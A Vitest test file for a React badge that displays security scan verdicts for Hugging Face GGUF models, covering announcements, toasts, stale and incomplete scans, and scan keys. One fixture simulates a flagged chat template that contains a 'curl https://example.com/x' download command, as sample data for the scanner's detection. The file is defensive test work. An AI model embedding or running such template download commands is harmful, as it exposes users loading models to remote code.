import { act, cleanup, fireEvent, render, screen } from '@testing-library/react';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

const { socket, api, toast } = vi.hoisted(() => {
  const handlers = new Map();
  return {
    socket: {
      on: (event, fn) => { if (!handlers.has(event)) handlers.set(event, new Set()); handlers.get(event).add(fn); },
      off: (event, fn) => handlers.get(event)?.delete(fn),
      emit: vi.fn(),
      receive: (event, data = {}) => { for (const fn of handlers.get(event) || []) fn(data); },
    },
    api: { getModelScans: vi.fn(), getModelScan: vi.fn(), runModelScan: vi.fn() },
    toast: { error: vi.fn(), warning: vi.fn() },
  };
});
vi.mock('../../services/socket', () => ({ default: socket }));
vi.mock('../../services/apiLocalLlm.js', () => api);
vi.mock('../ui/Toast', () => ({ default: toast }));

import ModelScanBadge from './ModelScanBadge.jsx';
import { ModelScanProvider } from './ModelScanContext.jsx';
import { modelScanKey, scanTargetFromModelId } from '../../lib/modelScanKey.js';
import { recordStatuses } from '../../test/recordStatuses.js';

const flush = () => act(async () => {});
const target = { repo: 'example/Demo-GGUF', quant: 'Q4_K_M' };
const request = { backend: 'ollama', modelId: 'hf.co/example/Demo-GGUF:Q4_K_M' };
const record = (overrides = {}) => ({
  key: 'example/demo-gguf:q4_k_m', repo: 'example/Demo-GGUF', verdict: 'clean', counts: { danger: 0, warn: 0, info: 0 },
  scannedAt: new Date().toISOString(), revision: 'abc1234567', files: [{ name: 'demo.Q4_K_M.gguf', status: 'scanned' }],
  findings: [], templates: [], notes: [], trigger: 'manual', ...overrides,
});

const renderBadge = () => render(<ModelScanProvider><ModelScanBadge target={target} request={request} /></ModelScanProvider>);

beforeEach(() => {
  Object.defineProperty(document, 'visibilityState', { configurable: true, value: 'visible' });
  api.getModelScans.mockResolvedValue({ scans: [] });
  api.getModelScan.mockResolvedValue({ scan: record() });
});
afterEach(() => { cleanup(); vi.clearAllMocks(); });

describe('ModelScanBadge', () => {
  it('offers a scan, runs it with the install id and shows the verdict', async () => {
    api.runModelScan.mockResolvedValue({ scan: record() });
    renderBadge();
    await flush();
    fireEvent.click(screen.getByRole('button', { name: 'Security scan' }));
    await flush();
    expect(api.runModelScan).toHaveBeenCalledWith(request);
    fireEvent.click(screen.getByRole('button', { name: 'Scan clean' }));
    expect(screen.getByText(/A clean scan is not a guarantee/)).toBeTruthy();
    expect(screen.getByText(/revision abc1234/)).toBeTruthy();
  });

  it.each([
    ['clean', 'no findings', {}],
    ['clean', 'no warnings, 2 notes', { counts: { danger: 0, warn: 0, info: 2 } }],
    ['clean', 'no findings, for another revision than the downloaded copy', { stale: true, localRevision: 'def4567890' }],
    ['warn', '2 warnings', { counts: { danger: 0, warn: 2, info: 0 } }],
    ['danger', '1 dangerous finding', { counts: { danger: 1, warn: 3, info: 0 } }],
    ['partial', 'incomplete, part of the model was not read', { incomplete: true }],
    ['error', 'the scan failed', { error: 'Offline' }],
  ])('announces the verdict of a %s scan once: %s', async (verdict, words, overrides) => {
    const scan = record({ verdict, ...overrides });
    let finish;
    api.runModelScan.mockReturnValue(new Promise((resolve) => { finish = resolve; }));
    renderBadge();
    await flush();
    const said = recordStatuses();
    fireEvent.click(screen.getByRole('button', { name: 'Security scan' }));
    await flush();
    await act(async () => socket.receive('modelScan:updated', { key: scan.key, scan }));
    await act(async () => finish({ scan }));
    expect(said.filter((text) => text !== 'Loading...')).toEqual([
      'Scanning example/Demo-GGUF',
      `Security scan of example/Demo-GGUF: ${words}`,
    ]);
    expect(toast.error).not.toHaveBeenCalled();
    expect(toast.warning).not.toHaveBeenCalled();
  });

  it('stops saying that it scans when the request fails', async () => {
    api.runModelScan.mockRejectedValue(new Error('Offline'));
    renderBadge();
    await flush();
    fireEvent.click(screen.getByRole('button', { name: 'Security scan' }));
    await flush();
    expect(screen.getByRole('status')).toBeEmptyDOMElement();
  });

  it('applies a pushed install scan, toasts a danger verdict and lists findings with the template', async () => {
    renderBadge();
    await flush();
    const danger = record({
      verdict: 'danger', trigger: 'install', counts: { danger: 1, warn: 0, info: 0 },
      findings: [{ severity: 'danger', code: 'template_remote_download', message: 'Template contains a command that downloads a file', source: 'demo.Q4_K_M.gguf → tokenizer.chat_template', excerpt: 'curl https://example.com/x' }],
      templates: [{ sha256: 'h1', sources: ['demo.Q4_K_M.gguf → tokenizer.chat_template'], chars: 40 }],
    });
    api.getModelScan.mockResolvedValue({ scan: { ...danger, templates: [{ ...danger.templates[0], text: '{{ "curl https://example.com/x" }}' }] } });
    await act(async () => socket.receive('modelScan:updated', { key: danger.key, scan: danger }));
    await flush();
    expect(toast.error).toHaveBeenCalledWith(expect.stringContaining('1 dangerous finding'));
    expect(api.getModelScans).toHaveBeenCalledTimes(1);

    fireEvent.click(screen.getByRole('button', { name: 'Scan: dangerous' }));
    await flush();
    expect(screen.getByText('Template contains a command that downloads a file')).toBeTruthy();
    expect(screen.getByText('curl https://example.com/x')).toBeTruthy();
    expect(screen.getByText('{{ "curl https://example.com/x" }}')).toBeTruthy();
    expect(api.getModelScan).toHaveBeenCalledWith(danger.key, { silent: true });
  });

  it('never shows unread coverage or an outdated revision as clean', async () => {
    api.getModelScans.mockResolvedValue({ scans: [record({ verdict: 'partial', incomplete: true, notes: ['No GGUF file in the repo matches Q4_K_M'] })] });
    const first = renderBadge();
    await flush();
    fireEvent.click(screen.getByRole('button', { name: 'Scan incomplete' }));
    expect(screen.getByText(/part of this model was not read/)).toBeTruthy();
    expect(screen.queryByText(/A clean scan is not a guarantee/)).toBeNull();
    first.unmount();

    api.getModelScans.mockResolvedValue({ scans: [record({ stale: true, localRevision: 'def4567890' })] });
    renderBadge();
    await flush();
    fireEvent.click(screen.getByRole('button', { name: 'Scan outdated' }));
    expect(screen.getByText(/downloaded copy is revision def4567/)).toBeTruthy();
    expect(screen.queryByText(/A clean scan is not a guarantee/)).toBeNull();
  });

  it('renders nothing for a model that is not on Hugging Face', async () => {
    render(<ModelScanProvider><div data-testid="badge"><ModelScanBadge target={scanTargetFromModelId('ollama', 'llama3.2')} /></div></ModelScanProvider>);
    await flush();
    expect(screen.getByTestId('badge')).toBeEmptyDOMElement();
  });
});

describe('modelScanKey', () => {
  it('matches the server key for both backends', () => {
    expect(modelScanKey(scanTargetFromModelId('ollama', 'hf.co/example/demo-gguf:q4_k_m'))).toBe('example/demo-gguf:q4_k_m');
    expect(modelScanKey(scanTargetFromModelId('lmstudio', 'example/Demo-GGUF@Q4_K_M'))).toBe('example/demo-gguf:q4_k_m');
    expect(modelScanKey(scanTargetFromModelId('ollama', 'hf.co/example/demo:latest'))).toBe('example/demo');
  });
});
